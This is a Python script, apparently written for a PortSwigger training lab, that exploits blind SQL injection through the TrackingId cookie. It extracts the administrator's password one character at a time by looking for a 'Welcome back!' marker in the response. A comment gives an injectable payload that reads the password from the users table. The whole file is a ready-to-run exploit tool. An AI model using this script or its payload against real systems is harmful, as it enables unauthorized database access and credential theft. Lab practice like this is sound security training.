"""
Blind SQLi brute-force tool for PortSwigger Lab 11
(Blind SQL injection with conditional responses).

Condition is TRUE when the response body contains the string MARKER
(default: "Welcome back!").
"""
import requests
import string

MARKER = "Welcome back!"
CHARSET = string.ascii_lowercase + string.digits


def main():
    url = input("Input URL: ").strip()
    template = input(
        "Input cookie template "
        "(use {i} for position and {char} for the tested char): "
    ).strip()
    # Example:
    # XYZABC' AND (SELECT SUBSTRING(password,{i},1) FROM users WHERE username='administrator')='{char}

    session = requests.Session()
    password = ""

    print("Brute forcing...")
    for i in range(1, 50):
        found = False
        for char in CHARSET:
            cookies = {"TrackingId": template.format(i=i, char=char)}
            response = session.get(url, cookies=cookies, timeout=10)

            if MARKER in response.text:
                password += char
                print(f"[{i}] found '{char}' -> password so far: {password}")
                found = True
                break

        if not found:
            print("No more characters matched. Done.")
            break

    print(f"\nPassword = {password}")


if __name__ == "__main__":
    main()
